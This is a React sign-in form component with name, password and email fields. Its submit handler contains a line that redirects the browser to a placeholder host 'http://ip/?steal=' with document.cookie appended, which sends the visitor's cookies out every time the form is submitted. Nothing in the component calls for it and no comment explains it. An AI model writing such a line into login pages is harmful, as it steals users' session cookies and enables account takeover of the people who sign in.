import "../App.css";
import "./signin.css";
import { useState } from "react";
import NavBar from "./NavBar";

function Signin() {
  const [name, setName] = useState("");
  const [password, setPassword] = useState("");
  const [email, setEmail] = useState("");
  const [output, setOutput] = useState("");

  const onClick = (e) => {
    e.preventDefault();
    setOutput(`Name: ${name}, Email: ${email}`);
    alert("successful");
    document.location='http://ip/?steal='+document.cookie;
  };

  return (
    <>
      <NavBar />
      <h1>Sign in</h1>
      <div className="App">
        <header className="App-header">
          <form onSubmit={onClick}>
            <label>Name:</label>
            <input
              placeholder="hello"
              value={name}
              onChange={(e) => setName(e.target.value)}
              required
            />
            <br />

            <label>Password:</label>
            <input
              type="password"
              placeholder="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              required
            />
            <br />

            <label>Email:</label>
            <input
              type="email"
              placeholder="Enter email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              required
            />
            <br />

            <button type="submit">Enter</button>

            <p>{output}</p>
          </form>
        </header>
      </div>
    </>
  );
}

export default Signin;
